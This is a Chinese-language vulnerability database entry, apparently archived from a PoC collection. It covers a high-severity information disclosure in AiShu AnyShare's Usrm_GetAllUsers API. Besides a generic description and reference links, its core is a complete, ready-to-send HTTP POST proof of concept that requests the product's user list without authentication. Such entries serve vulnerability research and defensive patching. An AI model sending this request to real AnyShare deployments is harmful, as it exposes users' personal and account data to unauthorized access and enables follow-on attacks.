---
title: 爱数-AnyShare Usrm_GetAllUsers 敏感信息泄漏漏洞
cve: ''
severity: 高危
type: 敏感信息泄露
vendor: ''
product: 爱数AnyShare
published: '2024-11-08'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/ff740696-90a6-48ed-9d18-94b7b17b7976
biupoc_url: https://poc.biu.life/ti/uUlcWAyUtIr1j2m-JYPQ2webiW-1eAP299a_LWVdyV57Agpq2Vcm7NLQ1B43_REZHBcgkYmRSxtlLUIhSkcVPD_zGM6okblUH1yiisSbALIr
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%8A%E6%B5%B7%E7%88%B1%E6%95%B0%E4%BF%A1%E6%81%AF/%E7%88%B1%E6%95%B0AnyShare%E6%99%BA%E8%83%BD%E5%86%85%E5%AE%B9%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0Usrm_GetAllUsers%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3835976.html
- https://cn-sec.com/archives/3835975.html
- https://github.com/Bu0uCat/AnyShare-
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://www.6cloudtech.com/portal/article/index/id/1377.html
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11
- https://www.6cloudtech.com/portal/article/index/id/1410.html
- https://blog.csdn.net/2303_77176437/category_12825452.html
- https://cn-sec.com/archives/tag/%E7%88%B1%E6%95%B0anyshare
---

# 爱数-AnyShare Usrm_GetAllUsers 敏感信息泄漏漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/uUlcWAyUtIr1j2m-JYPQ2webiW-1eAP299a_LWVdyV57Agpq2Vcm7NLQ1B43_REZHBcgkYmRSxtlLUIhSkcVPD_zGM6okblUH1yiisSbALIr) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：敏感信息泄露
- **影响产品**：爱数AnyShare
- **收录日期**：2024-11-08
- **PoC 状态**：Public

## 描述

敏感信息泄露漏洞是指由于系统或应用程序的安全措施不足，导致敏感信息（如用户数据、系统配置、内部通信等）被未授权的第三方获取。这种漏洞可能由于不当的配置、缺乏访问控制、不安全的数据处理和传输等原因造成。攻击者可能利用泄露的信息进行进一步的攻击，如身份盗窃、欺诈、数据篡改等。

## PoC

```http
POST /api/ShareMgnt/Usrm_GetAllUsers HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Connection: keep-alive
Content-Length: 7
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/113.0.5672.127 Safari/537.36

[1,100]
```

独立文件：[`pocs/2024/2024_爱数-anyshare-usrm-getallusers-敏感信息泄漏漏洞.http`](../../pocs/2024/2024_爱数-anyshare-usrm-getallusers-敏感信息泄漏漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/ff740696-90a6-48ed-9d18-94b7b17b7976
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%8A%E6%B5%B7%E7%88%B1%E6%95%B0%E4%BF%A1%E6%81%AF/%E7%88%B1%E6%95%B0AnyShare%E6%99%BA%E8%83%BD%E5%86%85%E5%AE%B9%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0Usrm_GetAllUsers%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3835976.html
- https://cn-sec.com/archives/3835975.html
- https://github.com/Bu0uCat/AnyShare-
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://www.6cloudtech.com/portal/article/index/id/1377.html
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11
- https://www.6cloudtech.com/portal/article/index/id/1410.html
- https://blog.csdn.net/2303_77176437/category_12825452.html
- https://cn-sec.com/archives/tag/%E7%88%B1%E6%95%B0anyshare
